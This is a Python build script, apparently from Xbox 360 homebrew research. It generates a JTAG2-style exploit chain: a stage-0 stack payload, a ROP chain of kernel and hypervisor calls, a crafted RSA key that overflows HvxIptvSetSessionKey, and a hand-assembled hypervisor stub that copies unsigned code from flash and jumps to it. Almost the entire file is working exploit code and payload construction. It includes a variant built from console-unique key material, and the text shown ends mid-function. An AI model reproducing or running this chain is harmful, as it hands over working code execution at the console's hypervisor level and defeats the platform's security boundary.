"""W3: JTAG2 stage 0 (`payload.bin`) and stage-1 chain (`jtag2raw.bin` for xeBuild's
[rawpatch], the default carrier; or the `jtag2.bin` addon, the fallback; PLAN.md §4.3).

Everything that FullChain already has comes from FullChain, by import:
- Stage 0 is `dma.build_stack_payload`, with its module constants pointed at
  the JTAG2 window (PLAN.md §4.2). The SMC DMAs this page from NAND 0x200
  to the Phase1 stack.
- Most of the chain is sliced out of `iptv.build_chain_words`: affinity,
  temp allocation, the key vault and game region, the image mapping, both
  keys, the controlled input, the IPTV call and the closing `DbgBreakPoint`.
  FullChain's chain is built against JTAG2's data addresses, and each
  sliced `m_call_func` block is decoded and asserted before use.
- The data segment is `iptv.build_data_segment`, with the private key from
  `rsa.build_private_key`. The key's return address (q's top qword)
  becomes the HV stub in the temp page (PLAN.md §4.4).

What's new:
- Dropped: the XeLL page allocation and the XeLL copies.
- New `m_call_func` blocks (FullChain's macro):
  - a memcpy of the HV stub to the temp page at +0x8000;
  - `HvxPostOutput` markers (D-codes below).
- Layout (PLAN.md §4.3): landing record, ROP, then data. The copy starts
  0x18 below FullChain's r1 start, 0x3A06F9F8, so the unused stack below
  it is still the callees' scratch. Callee frames only grow below r1, which
  only moves up through the ROP, so they never reach the data.
- The HV stub, in HV real mode (HRMOR bypassed by 0x8000... addresses):
  - `freeboot` landing: payload.S `ex_code`. POST 0x10, copy freeboot's
    0x1000-byte slot from flash 0x90000 to 0x1C000000 with
    `dcbst`/`icbi`/`sync`/`isync` per word, POST 0x11, jump to it.
  - `post` landing: POST 0xDE, then spin. It splits "HV executes our code"
    from "freeboot runs".

POST markers, after the boot's 0x6A (that 17559 never posts D-codes is
inferred):
  D0 chain running (stage 0 and the pivot worked)
  D1 thread 0, temp page allocated, HV stub copied into it (W1.4)
  D2 key vault created, game region key set
  D3 image mapping and both IPTV keys set; next is the overflow
  DF HvxIptvSetSessionKey returned: the overflow didn't take
  DE the HV ran the stub (`post` landing only)

Variants, each written as `payload.bin` + `jtag2.bin` in `out/w3/<name>/`:
  h2      chain up to D3, then DbgBreakPoint: no HV exploit
  h3      full chain, HV lands on the freeboot stub
  h3post  full chain, HV lands on the POST stub
  h3map   h2 up to HvxCreateImageMapping, then POST its status's low byte (one
          cf_dispatch record calls HvxPostOutput with the call's r3), then
          DbgBreakPoint. 56 is 0xC0000156, the MFG-mode rejection (ida/h3_mfg.py)
  h3kv    full chain by the ex-KV route, HV lands on the freeboot stub:
          instead of the mapping and HvxKeysExSetKey, zero 0x4000 bytes of the
          temp page, copy the key to 0xA18 and the digest to 0, RC4 0x10..0x4000
          (exkv.py), POST D2, HvxKeysExLoadKeyVault, POST its status's low byte
          (00 accepted, 0A rejected, 02 gate), stall 1.5 s, POST D3, then the
          IPTV call as before. Its addon holds 0x20 bytes derived from the CPU
          key: console-unique
  h3kvpost  the same, HV lands on the POST stub
  h3kvraw   h3kv's chain, carried by xeBuild's [rawpatch] at NAND RAW_NAND (the SMC config
            block's spare pages) instead of the addon: `payload.bin` + `jtag2raw.bin`.
            Stage 0 differs from h3kv's only in the map address and the copy source

Carriers (PLAN.md §4.3):
- Default, the raw variants (`h3kvraw`): `jtag2raw.bin` is the chain itself.
  The version folder's ini gets `[rawpatch]` `jtag2raw.bin,0xF7D000`
  (build_image.py). No addon.
- Fallback, the addon: `jtag2.bin` = FFFFFFFF (ends patch set 4 where the
  stock file did), zero padding, the chain at NAND CHAIN_NAND, then FFFFFFFF
  (stripped by xeBuild). xeBuild's append is modelled with
  `jtag2pa.append_addons`. `-a jtag2` must be the last addon. Give the names
  of any addons that go before it.

usage: python jtag2_chain.py [bin_dir] [out_dir] [addon_before_jtag2 ...]
"""

import contextlib
import hashlib
import os
import struct
import sys

import capstone

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, "..", ".."))
sys.path.insert(0, os.path.join(ROOT, "Xbox360FullChain"))
sys.path.insert(0, os.path.join(HERE, "ida"))
sys.path.insert(0, HERE)
# The FullChain modules come from its jtag2 branch (2d8feb2); its mfg-mode branch has no dma.py.
if not os.path.exists(os.path.join(ROOT, "Xbox360FullChain", "dma.py")):
    sys.exit("Xbox360FullChain isn't on its jtag2 branch: git -C Xbox360FullChain checkout jtag2")
import dma  # noqa: E402  (FullChain)
import exkv  # noqa: E402
import iptv  # noqa: E402  (FullChain)
import rsa  # noqa: E402  (FullChain)
from gadgets import FUNCS, GADGETS, g_call_stack_rest28, g_cf_dispatch, g_rest29, m_call_func  # noqa: E402  (FullChain)
from jtag2pa import (POST, PATCHES_END, PATCHES_MAX, SLOT, addi, append_addons,  # noqa: E402
                     d_form, li, lis, ori)
from w1_patchset4 import parse_sets  # noqa: E402

# NAND (xeBuild log of the probe build, work/xebuild/build_probe.log:261-262)
FREEBOOT_NAND = 0x90000    # "adding freeboot.bin at raw offset 0x00090000 len 0xd40"
FREEBOOT_SLOT = 0x1000     # up to the patches; freeboot is 0xD40 today
PATCHES_NAND = 0x91000     # "adding patches_falcon.bin at raw offset 0x00091000"
CHAIN_NAND = 0x92000       # fixed, so payload.bin doesn't move with the addons (PLAN.md §4.3)
WINDOW_NAND = 0x90000      # one 64 KB MmMapPCISpace window for the chain (PLAN.md §4.2)
WINDOW_VA = iptv.MM_PCI_SPACE_MAPPING_BASE   # 0x7FED0000
WINDOW_SIZE = 0x10000
# [rawpatch] carrier (STATUS.md, "Chain in the SMC config block?"): block 0x3DF is the SMC config
# (SMCCFG_OFFSET_16M 0xF7C000, xeBuild-reBuild/src/xebuild.h:142); xeBuild fills only its first
# 0x1000 bytes (smcPage, image_write.c:52, 984). Block 0x3E0 starts the bad-block spare area.
RAW_NAND = 0xF7D000
RAW_WINDOW = 0xF70000      # the 64 KB window holding RAW_NAND
RAW_END = 0xF80000
RAW = {"h3kvraw": "h3kv"}  # raw variant: its base variant's chain

# Stack (FullChain dma.py; W1.9 measured the stage page VA 0x3A074E00, STATUS.md hardware log)
STAGE_PAGE_VA = 0x3A074E00
LIVE_PAGE = dma.SMC_STACK_PAGE_VA            # 0x3A074000: the chain must end below it
START = dma.SMC_CHAIN_START                  # FullChain's r1 at the pivot, 0x3A06D000 + 0x29F8
LANDING = 0x18                               # dma.build_chain: pivot_r31's record, ends at START
DEST = START - LANDING

# HV stub (iptv.py TEMP_PHYS; payload.S ex_code's registers)
STUB_OFF = 0x8000
STUB_PA = iptv.TEMP_PHYS + STUB_OFF          # 0x04018000; also the SMC's spare DMA target, used before this
STUB_VA = iptv.TEMP_VA + STUB_OFF
HV_FLASH = 0x80000200_00000000 | (iptv.FLASH_CPU_BASE + FREEBOOT_NAND)   # payload.S r5
HV_CODE = 0x80000000_1C000000                # payload.S CODE_BASE, r6
HV_POST = 0x80000200_00061010                # payload.S r7

# Stage-0 probes that bisect H2's stop at 0x6A (STATUS.md, H2 result). Each carries h2's
# chain and addon unchanged, and parks the boot at the trigger, before XeKeysLockSystemUpdate.
#   s0entry  rest29, HvxPostOutput(D8), HvxPostOutput(D9), spin: HalSendSMCMessage returned into stage 0
#   s0copy   H2's stage 0 with pivot_r31 swapped for HvxPostOutput: after the map and the memcpy
#            from flash, POST shows memcpy's return (DEST) low byte, E0, then 00 forever
#            (HvpPostOutput posts r3 << 56 and returns 0, HV 0x2540)
#   s1copy   s0copy with stage 0's XeCryptBnDw_Copy (below): POST shows the source end's low byte,
#            B4, then 00 forever while powered
PROBES = {"s0entry": ("h2", "entry"), "s0copy": ("h2", "copy"), "s1copy": ("h2", "copy-dw")}
PROBE_MARK = {"entry": 0xD8, "chained": 0xD9}
SPIN = 0x80071670      # `b .` in KiBugCheckDebugBreak, right after pivot_r31 (ida/h2_probe.py)
# XeCryptBnDw_Copy(src, dst, count): a lwz/stwx loop, no `ld`, no `dcbt` (ida/h2_probe.py). Stage 0
# copies the chain from the flash window with it instead of memcpy (`ld` + `dcbt`): s0copy stalled
# before memcpy returned, and the kernel (HalpFlagsInitialization) and the HV (CopyBy64) read flash
# only with 32-bit loads (STATUS.md, H2a/H2b results).
DW_COPY = 0x80111720

MARK = {"run": 0xD0, "temp": 0xD1, "kv": 0xD2, "keys": 0xD3, "stub": 0xDE, "returned": 0xDF}
# name: (full chain, HV landing, stop after this block and post its status, key route)
#   route "attu": FullChain's image mapping and HvxKeysExSetKey (refused in MFG mode, H3m)
#   route "exkv": load an extended key vault that holds the key (exkv.py, ida/h3_exkv.py)
VARIANTS = {"h2": (False, "freeboot", None, "attu"), "h3": (True, "freeboot", None, "attu"),
            "h3post": (True, "post", None, "attu"), "h3map": (False, "freeboot", "mapping", "attu"),
            "h3kv": (True, "freeboot", None, "exkv"), "h3kvpost": (True, "post", None, "exkv")}
# Kernel functions the ex-KV route calls (ida/h3_exkv.py checks each name and its first words)
KFUNCS = {"memset": 0x8010D110, "XeCryptRc4": 0x801150E0, "KeStallExecutionProcessor": 0x80073484,
          "HvxKeysExLoadKeyVault": 0x80108550}
STALL_US = 1500000    # holds the vault-load status on the POST reader for 1.5 s (the user's reader is slow)

M64 = (1 << 64) - 1
CALL_SIZE = 0x1C0     # one m_call_func block
DBG_SIZE = 0xC0       # m_dbg_break
STATUS_SIZE = 0x60    # g_cf_dispatch(POST): the call's cf_dispatch epilogue pops it, POST gets r3


@contextlib.contextmanager
def patched(mod, **values):
    """Point FullChain module constants elsewhere for one call, then restore them."""
    old = {k: getattr(mod, k) for k in values}
    try:
        for k, v in values.items():
            setattr(mod, k, v)
        yield
    finally:
        for k, v in old.items():
            setattr(mod, k, v)


# --- PowerPC 64 encodings (each checked by capstone in check_stub) -----------
def oris(ra, rs, uimm): return d_form(25, rs, ra, uimm)
def lwz(rt, d, ra): return d_form(32, rt, ra, d)
def stw(rs, d, ra): return d_form(36, rs, ra, d)
def std(rs, ds, ra): assert ds % 4 == 0; return (62 << 26) | (rs << 21) | (ra << 16) | (ds & 0xFFFC)
def rldicr(ra, rs, sh, me): return (30 << 26) | (rs << 21) | (ra << 16) | ((sh & 31) << 11) | (((me & 31) << 1 | me >> 5) << 5) | (1 << 2) | ((sh >> 5) << 1)
def x_form(rb, ra, xo): return (31 << 26) | (ra << 16) | (rb << 11) | (xo << 1)
def dcbst(ra, rb): return x_form(rb, ra, 54)
def icbi(ra, rb): return x_form(rb, ra, 982)
SYNC, ISYNC, BLR = 0x7C0004AC, 0x4C00012C, 0x4E800020
def mtlr(rs): return 0x7C0803A6 | (rs << 21)
def mtctr(rs): return 0x7C0903A6 | (rs << 21)
def bdnz(pc, to): d = to - pc; assert -0x8000 <= d < 0 and d % 4 == 0; return (16 << 26) | (16 << 21) | (d & 0xFFFC)
def b_self(): return 0x48000000


def imm(v):
    return str(v) if v < 10 else hex(v)     # capstone's style


def stub(landing):
    """[(word, capstone text)] for the HV stub at STUB_PA."""
    rows = []

    def e(w, t):
        rows.append((w, t))

    def const64(r, v):
        """r = v, for v = 0x8000xxxx_yyyy0000 + low (startup2.S builds its stack the same way)."""
        hi, lo = v >> 32, v & 0xFFFFFFFF
        assert hi & 0xFFFF0000 == 0x80000000
        e(lis(r, 0x8000), "lis r%d, -0x8000" % r)                    # capstone shows the signed immediate
        if hi & 0xFFFF:
            e(ori(r, r, hi & 0xFFFF), "ori r%d, r%d, %s" % (r, r, imm(hi & 0xFFFF)))
        e(rldicr(r, r, 32, 31), "sldi r%d, r%d, 0x20" % (r, r))
        if lo >> 16:
            e(oris(r, r, lo >> 16), "oris r%d, r%d, %s" % (r, r, imm(lo >> 16)))
        if lo & 0xFFFF:
            e(ori(r, r, lo & 0xFFFF), "ori r%d, r%d, %s" % (r, r, imm(lo & 0xFFFF)))

    def post(code):
        e(li(3, code), "li r3, 0x%x" % code)
        e(rldicr(3, 3, 56, 7), "sldi r3, r3, 0x38")
        e(std(3, 0, 7), "std r3, 0(r7)")

    const64(7, HV_POST)
    if landing == "post":
        post(MARK["stub"])
        e(b_self(), "b 0x%x" % (STUB_PA + 4 * len(rows)))
        return rows
    const64(5, HV_FLASH)
    const64(6, HV_CODE)
    post(0x10)                                       # ex_code from here on
    e(mtlr(6), "mtlr r6")
    e(li(4, FREEBOOT_SLOT // 4), "li r4, 0x%x" % (FREEBOOT_SLOT // 4))
    e(mtctr(4), "mtctr r4")
    loop = STUB_PA + 4 * len(rows)
    e(lwz(8, 0, 5), "lwz r8, 0(r5)")
    e(stw(8, 0, 6), "stw r8, 0(r6)")
    e(dcbst(0, 6), "dcbst 0, r6")
    e(icbi(0, 6), "icbi 0, r6")
    e(SYNC, "sync")
    e(ISYNC, "isync")
    e(addi(6, 6, 4), "addi r6, r6, 4")
    e(addi(5, 5, 4), "addi r5, r5, 4")
    e(bdnz(STUB_PA + 4 * len(rows), loop), "bdnz 0x%x" % loop)
    post(0x11)
    e(BLR, "blr")
    return rows


def check_stub(rows):
    md = capstone.Cs(capstone.CS_ARCH_PPC, capstone.CS_MODE_64 | capstone.CS_MODE_BIG_ENDIAN)
    code = struct.pack(">%dI" % len(rows), *[w for w, _ in rows])
    got = ["%s %s" % (i.mnemonic, i.op_str) if i.op_str else i.mnemonic for i in md.disasm(code, STUB_PA)]
    assert len(got) == len(rows), "capstone stopped at word %d" % len(got)
    for a, (g, (_, want)) in enumerate(zip(got, rows)):
        assert g == want, "%X: %r != %r" % (STUB_PA + 4 * a, g, want)


def run_stub(rows, limit=100000):
    """Execute the stub's words (only the forms stub() emits) from arbitrary registers.

    Returns (posts, copies [(dst, src)], flushes ok, exit (how, target))."""
    words = [w for w, _ in rows]
    r = [0xDEAD0000_0000_0000 + i for i in range(32)]
    lr = ctr = None
    pc, posts, copies, seq, val = STUB_PA, [], [], [], {}
    sx16 = lambda v: v - 0x10000 if v & 0x8000 else v  # noqa: E731
    rotl = lambda v, n: ((v << n) | (v >> (64 - n))) & M64 if n else v  # noqa: E731
    for _ in range(limit):
        i = (pc - STUB_PA) // 4
        assert 0 <= i < len(words), "ran off the stub at %X" % pc
        w = words[i]
        op, rt, ra, imm = w >> 26, (w >> 21) & 31, (w >> 16) & 31, w & 0xFFFF
        rb = (w >> 11) & 31
        base = r[ra] if ra else 0
        nxt = pc + 4
        if op == 14:
            r[rt] = (base + sx16(imm)) & M64
        elif op == 15:
            assert ra == 0
            r[rt] = (sx16(imm) << 16) & M64
        elif op == 24:
            r[ra] = r[rt] | imm
        elif op == 25:
            r[ra] = r[rt] | (imm << 16)
        elif op == 30:
            assert (w >> 2) & 7 == 1 and not w & 1            # rldicr
            sh = ((w >> 11) & 31) | ((w >> 1) & 1) << 5
            f = (w >> 5) & 63
            me = (f >> 1) | (f & 1) << 5
            r[ra] = rotl(r[rt], sh) & (M64 ^ ((1 << (63 - me)) - 1))
        elif op == 62:
            assert w & 3 == 0
            ea = (base + sx16(imm & 0xFFFC)) & M64
            assert ea == HV_POST, hex(ea)
            posts.append(r[rt])
        elif op == 32:
            val[rt] = ("flash", base)
            r[rt] = 0
        elif op == 36:
            assert val.get(rt, (None,))[0] == "flash"
            copies.append((base, val[rt][1]))
            seq.append(("stw", base))
        elif op == 31:
            xo = (w >> 1) & 0x3FF
            if xo == 467:                                      # mtspr
                spr = ((w >> 16) & 31) | ((w >> 11) & 31) << 5
                if spr == 8:
                    lr = r[rt]
                elif spr == 9:
                    ctr = r[rt]
                else:
                    raise AssertionError("spr %d" % spr)
            elif xo in (54, 982):
                seq.append(("dcbst" if xo == 54 else "icbi", (r[ra] if ra else 0) + r[rb]))
            elif xo == 598:
                seq.append(("sync", None))
            else:
                raise AssertionError("xo %d" % xo)
        elif w == ISYNC:
            seq.append(("isync", None))
        elif op == 16:
            assert (w >> 21) & 31 == 16 and not w & 3          # bdnz
            ctr = (ctr - 1) & M64
            if ctr:
                nxt = pc + sx16(w & 0xFFFC)
        elif w == BLR:
            return posts, copies, seq, ("blr", lr)
        elif w == b_self():
            return posts, copies, seq, ("spin", pc)
        else:
            raise AssertionError("word %08X at %X not modelled" % (w, pc))
        pc = nxt
    raise AssertionError("no exit")


# --- FullChain's chain, sliced ------------------------------------------------
FC_CALLS = (          # iptv.build_chain_words with xell_flash, after the affinity prologue
    "MmAllocatePhysicalMemoryEx", "MmAllocatePhysicalMemoryEx",
    *(["MmMapPCISpace", "memcpy"] * 4),
    "XeKeysExCreateKeyVault", "memcpy", "HvxKeysSetKey",
    "memcpy", "HvxCreateImageMapping", "memcpy", "HvxKeysExSetKey", "HvxKeysExSetKey",
    "memcpy", "HvxIptvSetSessionKey")


def words(data):
    return struct.unpack(">%dI" % (len(data) // 4), data)


def decode_call(blk):
    """m_call_func's block -> (func, r3, r4, r5, r6, r7, r8); its fixed words asserted."""
    assert len(blk) == CALL_SIZE
    w = words(blk)
    q = lambda off: (w[off // 4] << 32) | w[off // 4 + 1]  # noqa: E731
    assert q(0x50) == GADGETS["rest31"] and w[0x58 // 4] == GADGETS["mr_r11_r31"]
    assert w[0xC8 // 4] == GADGETS["rest25"]
    assert w[0x158 // 4] == GADGETS["cf_preload_exit_r11"]
    assert w[0x1B8 // 4] == GADGETS["cf_dispatch"] and q(0x1B0) >> 32 == 0
    return (q(0x1B0), q(0x150), q(0x140), q(0x138), q(0x130), q(0x128), q(0x120))


def call(func, **regs):
    b = iptv.Builder()
    m_call_func(b, func, **regs)
    return b.to_bytes()


def marker(code):
    return call(POST, r3=code)


def fullchain_parts(DATA):
    """FullChain's chain against our DATA, cut into (prologue, [call blocks], dbg)."""
    fc = iptv.build_chain_words(DATA, xell_flash=dma.SMC_XELL_FLASH).to_bytes()
    n = len(FC_CALLS)
    pro_len = len(fc) - n * CALL_SIZE - DBG_SIZE
    pro, dbg = fc[:pro_len], fc[-DBG_SIZE:]
    blocks = [fc[pro_len + i * CALL_SIZE: pro_len + (i + 1) * CALL_SIZE] for i in range(n)]
    calls = [decode_call(blk) for blk in blocks]
    assert [c[0] for c in calls] == [FUNCS[f] for f in FC_CALLS], "FullChain's chain changed"
    wd = words(dbg)
    assert wd[0x54 // 4] == FUNCS["DbgBreakPoint"] and wd[0x58 // 4] == GADGETS["cf_dispatch"]
    assert wd[0xB8 // 4] == GADGETS["rest31"]
    # The prologue is the affinity move: KeSetAffinityThread(current, 1, &old_affinity).
    wp = words(pro)
    assert FUNCS["KeSetAffinityThread"] in wp and DATA["old_affinity"] in wp
    assert pro_len == 0x210, hex(pro_len)
    return pro, blocks, calls, dbg


def private_key():
    with patched(rsa, XELL_ADDRESS=STUB_PA):
        key = rsa.build_private_key()
    key += bytes(len(rsa.PRIV_KEY) - len(key))
    # Only q's top qword (and n = p*q) differ from FullChain's key.
    half, cqw = rsa.IPTV_HALF_CQW, rsa.IPTV_CQW
    n_off, p_off = 0x10, 0x10 + cqw * 8
    q_off = p_off + half * 8
    big = lambda b, off, k: int.from_bytes(b"".join(b[off + 8 * i: off + 8 * i + 8][::-1] for i in range(k)), "little")  # noqa: E731
    for kb, top in ((rsa.PRIV_KEY, 0x8000000000000000 | rsa.XELL_ADDRESS), (key, 0x8000000000000000 | STUB_PA)):
        assert struct.unpack_from(">Q", kb, q_off + (half - 1) * 8)[0] == top
        assert big(kb, n_off, cqw) == big(kb, p_off, half) * big(kb, q_off, half)
    same = set(range(len(key))) - set(range(n_off, p_off)) - set(range(q_off + (half - 1) * 8, q_off + half * 8))
    assert all(key[i] == rsa.PRIV_KEY[i] for i in same)
    return key


def data_segment(base, key, stub_bytes, extra=b""):
    with patched(rsa, PRIV_KEY=key):
        data, A = iptv.build_data_segment(base, file_path=b"", with_game_region=True)
    assert len(data) % 8 == 0 and len(extra) % 8 == 0
    A["_extra"] = base + len(data)                   # ex-KV route: digest, then RC4 key
    A["_hv_stub"] = base + len(data) + len(extra)
    names = ["xell_file_path", "iptv_hv_image_info", "iptv_priv_key", "iptv_controlled_input",
             "old_affinity", "game_region", "extra", "hv_stub"]
    return data + extra + stub_bytes, {n: A["_" + n] for n in names}


def status_record():
    b = iptv.Builder()
    g_cf_dispatch(b, POST, GADGETS["cf_dispatch"])
    return b.to_bytes()


def rop(DATA, stub_len, full, stop=None, route="attu"):
    pro, blocks, calls, dbg = fullchain_parts(DATA)
    blk = dict(alloc=0, kv=10, game=11, setkey=12, info=13, mapping=14, key=15,
               auth=16, av=17, input=18, iptv=19)
    head = [marker(MARK["run"]), pro, blocks[blk["alloc"]],
            call(FUNCS["memcpy"], r3=STUB_VA, r4=DATA["hv_stub"], r5=stub_len),
            marker(MARK["temp"])]
    if route == "exkv":     # build the vault in the temp page and load it (exkv.py, ida/h3_exkv.py)
        assert not stop
        mid = [call(KFUNCS["memset"], r3=iptv.TEMP_VA, r4=0, r5=exkv.SIZE),
               call(FUNCS["memcpy"], r3=iptv.TEMP_VA + exkv.KEY_OFF, r4=DATA["iptv_priv_key"], r5=len(rsa.PRIV_KEY)),
               call(FUNCS["memcpy"], r3=iptv.TEMP_VA, r4=DATA["extra"], r5=0x10),
               call(KFUNCS["XeCryptRc4"], r3=DATA["extra"] + 0x10, r4=0x10, r5=iptv.TEMP_VA + 0x10, r6=exkv.SIZE - 0x10),
               marker(MARK["kv"]),
               call(KFUNCS["HvxKeysExLoadKeyVault"], r3=iptv.TEMP_PHYS, r4=exkv.SIZE), status_record(),
               call(KFUNCS["KeStallExecutionProcessor"], r3=STALL_US),
               marker(MARK["keys"])]
    else:
        assert route == "attu"
        mid = [blocks[blk["kv"]], blocks[blk["game"]], blocks[blk["setkey"]],
               marker(MARK["kv"]),
               blocks[blk["info"]], blocks[blk["mapping"]], blocks[blk["key"]],
               blocks[blk["auth"]], blocks[blk["av"]],
               marker(MARK["keys"])]
    parts = head + mid
    if full:
        parts += [blocks[blk["input"]], blocks[blk["iptv"]], marker(MARK["returned"])]
    if stop:
        assert stop == "mapping" and not full
        parts = parts[:parts.index(blocks[blk[stop]]) + 1] + [status_record()]
    parts.append(dbg)
    out = b"".join(parts)
    check_rop(out, len(pro), DATA, stub_len, full, stop, route)
    return out


def parse(r):
    """Call blocks and status records, in order. A status record is matched by its words
    (0x50 zero bytes, r31 = HvxPostOutput, LR = cf_dispatch), not by status_record()."""
    items, i = [], 0
    while i < len(r):
        ws = words(r[i:i + STATUS_SIZE])
        if ws[0x50 // 4:] == (0, POST, GADGETS["cf_dispatch"], 0) and not any(ws[:0x50 // 4]):
            items.append("status")
            i += STATUS_SIZE
        else:
            items.append(decode_call(r[i:i + CALL_SIZE]))
            i += CALL_SIZE
    assert i == len(r)
    return items


def check_rop(r, pro_len, DATA, stub_len, full, stop=None, route="attu"):
    """Decode the ROP's call blocks and compare them with the intended sequence."""
    F, K = FUNCS, KFUNCS
    head = [(POST, MARK["run"]),
            (F["MmAllocatePhysicalMemoryEx"], 1, 0x10000, iptv.PAGE_LARGE_PROTECT,
             iptv.TEMP_PHYS, iptv.TEMP_PHYS + 0x10000, 0x1000),
            (F["memcpy"], STUB_VA, DATA["hv_stub"], stub_len),
            (POST, MARK["temp"])]
    if route == "exkv":
        mid = [(K["memset"], iptv.TEMP_VA, 0, exkv.SIZE),
               (F["memcpy"], iptv.TEMP_VA + exkv.KEY_OFF, DATA["iptv_priv_key"], len(rsa.PRIV_KEY)),
               (F["memcpy"], iptv.TEMP_VA, DATA["extra"], 0x10),
               (K["XeCryptRc4"], DATA["extra"] + 0x10, 0x10, iptv.TEMP_VA + 0x10, exkv.SIZE - 0x10),
               (POST, MARK["kv"]),
               (K["HvxKeysExLoadKeyVault"], iptv.TEMP_PHYS, exkv.SIZE), "status",
               (K["KeStallExecutionProcessor"], STALL_US),
               (POST, MARK["keys"])]
    else:
        mid = [(F["XeKeysExCreateKeyVault"],),
               (F["memcpy"], iptv.TEMP_VA, DATA["game_region"], 2),
               (F["HvxKeysSetKey"], 0x1003, iptv.TEMP_PHYS, 2),
               (POST, MARK["kv"]),
               (F["memcpy"], iptv.TEMP_VA, DATA["iptv_hv_image_info"], len(iptv.ATTU_HV_IMAGE_INFO)),
               (F["HvxCreateImageMapping"], 1, iptv.TEMP_PHYS, iptv.ATTU_IMAGE_SIZE, iptv.ATTU_IMAGE_SIZE),
               (F["memcpy"], iptv.TEMP_VA, DATA["iptv_priv_key"], len(rsa.PRIV_KEY)),
               (F["HvxKeysExSetKey"], iptv.AUTH_KEY, iptv.TEMP_PHYS + iptv.KEY_SLOT, iptv.KEY_SLOT),
               (F["HvxKeysExSetKey"], iptv.AV_KEY, iptv.TEMP_PHYS, iptv.KEY_SLOT),
               (POST, MARK["keys"])]
    want = head + mid
    if full:
        want += [(F["memcpy"], iptv.TEMP_VA, DATA["iptv_controlled_input"], len(rsa.CONTROLLED_INPUT)),
                 (F["HvxIptvSetSessionKey"], 0, iptv.AV_KEY, iptv.TEMP_PHYS, len(rsa.CONTROLLED_INPUT)),
                 (POST, MARK["returned"])]
    if stop:
        assert stop == "mapping"
        want = want[:[w[0] for w in want].index(F["HvxCreateImageMapping"]) + 1] + ["status"]
    got = [decode_call(r[:CALL_SIZE])] + parse(r[CALL_SIZE + pro_len:-DBG_SIZE])
    assert len(got) == len(want), (len(got), len(want))
    for g, w in zip(got, want):
        if "status" in (g, w):
            assert g == w, (g, w)
        else:
            assert g[:len(w)] == w, ([hex(v) for v in g], [hex(v) for v in w])
    assert words(r[-DBG_SIZE:])[0x54 // 4] == F["DbgBreakPoint"]
    # Everything written into the temp page stays below the stub at +STUB_OFF.
    for g in got:
        if g == "status":
            continue
        if g[0] in (F["memcpy"], K["memset"]) and iptv.TEMP_VA <= g[1] < STUB_VA:
            assert g[1] - iptv.TEMP_VA + g[3] <= STUB_OFF
        if g[0] == K["XeCryptRc4"]:
            assert g[3] - iptv.TEMP_VA + g[4] <= STUB_OFF


def build(full, landing, stop=None, route="attu"):
    rows = stub(landing)
    check_stub(rows)
    stub_bytes = struct.pack(">%dI" % len(rows), *[w for w, _ in rows])
    key = private_key()
    extra = b"".join(exkv.material(key)) if route == "exkv" else b""   # console-unique: never print
    # ROP length doesn't depend on addresses: build once to place the data, then for real.
    rop_len = len(rop(data_segment(0, key, stub_bytes, extra)[1], len(stub_bytes), full, stop, route))
    data, DATA = data_segment(START + rop_len, key, stub_bytes, extra)
    r = rop(DATA, len(stub_bytes), full, stop, route)
    assert len(r) == rop_len
    landing_rec = struct.pack(">QQII", 0, 0, GADGETS["rest31"], 0)  # dma.build_chain's landing
    chain = landing_rec + r + data
    return chain, rows, DATA, LANDING + len(r)


def check_vault(chain, DATA):
    """Run the ex-KV route's vault steps on the chain's own bytes, as check_rop decoded them:
    zero, key at KEY_OFF, digest at 0, RC4 with the stored key; the HV's check must accept it."""
    at = lambda va, n: chain[va - DEST:va - DEST + n]  # noqa: E731
    key = at(DATA["iptv_priv_key"], len(rsa.PRIV_KEY))
    digest, rk = at(DATA["extra"], 0x10), at(DATA["extra"] + 0x10, 0x10)
    v = bytearray(exkv.SIZE)
    v[exkv.KEY_OFF:exkv.KEY_OFF + len(key)] = key
    v[:0x10] = digest
    v[0x10:] = exkv.rc4(rk, bytes(v[0x10:]))
    ok, pt = exkv.verify(bytes(v), exkv.cpukey())
    assert ok, "the HV would refuse this vault"
    slot = pt[exkv.KEY_OFF - 0x10:]
    assert slot[:len(key)] == key and struct.unpack_from(">I", slot)[0] == rsa.IPTV_CQW
    assert 8 * rsa.IPTV_CQW == len(rsa.CONTROLLED_INPUT)       # HvpIptvSetSessionKey's 0xC8006005 test


def stage0(chain_len, copy="dw", chain_nand=CHAIN_NAND, window_nand=WINDOW_NAND):
    assert window_nand % WINDOW_SIZE == 0 and window_nand <= chain_nand
    src = WINDOW_VA + (chain_nand - window_nand)
    assert src + chain_len <= WINDOW_VA + WINDOW_SIZE
    with patched(dma, SMC_CHAIN_FLASH=window_nand, SMC_CHAIN_BASE=DEST, SMC_CHAIN_START=START), \
            patched(iptv, MM_PCI_SPACE_MAPPING_BASE=src):
        page = dma.build_stack_payload(chain_len)
    # Against FullChain's own stage 0, only the map address, memcpy source, length and
    # destination words differ.
    stock_len = len(dma.build_chain())
    stock = dma.build_stack_payload(stock_len)
    assert len(page) == len(stock) == 0x200
    swaps = {(iptv.FLASH_CPU_BASE + dma.SMC_CHAIN_FLASH, iptv.FLASH_CPU_BASE + window_nand),
             (iptv.MM_PCI_SPACE_MAPPING_BASE, src), (stock_len, chain_len), (dma.SMC_CHAIN_BASE, DEST)}
    diff = [(a, b) for a, b in zip(words(stock), words(page)) if a != b]
    assert sorted(diff) == sorted(swaps), diff
    assert words(page)[2] == GADGETS["rest29"]            # saved LR at +0x08
    assert (START - 0x70) in words(page)                  # pivot_r31's r31: unchanged
    if copy == "memcpy":                                  # H2 and the s0 probes as flashed
        return page
    # Same records, XeCryptBnDw_Copy: cf_preload passes r3 = r31 (src), r4 = r29 (dst), r5 = r30 (words).
    assert copy == "dw" and chain_len % 4 == 0
    w = list(words(page))
    at = {v: w.index(v) for v in (FUNCS["memcpy"], src, DEST, chain_len)}
    assert all(w.count(v) == 1 for v in at)
    w[at[FUNCS["memcpy"]]], w[at[src]], w[at[DEST]], w[at[chain_len]] = DW_COPY, DEST, src, chain_len // 4
    return struct.pack(">%dI" % len(w), *w)


def probe_stage0(kind, chain_len):
    if kind in ("copy", "copy-dw"):
        w = list(words(stage0(chain_len, "memcpy" if kind == "copy" else "dw")))
        assert w.count(GADGETS["pivot_r31"]) == 1
        w[w.index(GADGETS["pivot_r31"])] = POST
        return struct.pack(">%dI" % len(w), *w)
    assert kind == "entry"

    def entry(_):
        b = iptv.Builder()
        g_rest29(b, 0, 0, 0, GADGETS["call_stack_rest28"])       # skips the reply, as stage 0 does
        g_call_stack_rest28(b, PROBE_MARK["entry"], POST, 0, 0, 0, GADGETS["call_stack_rest28"])
        g_call_stack_rest28(b, PROBE_MARK["chained"], POST, 0, 0, 0, SPIN)
        return b.to_bytes()
    with patched(dma, build_stage0=entry):
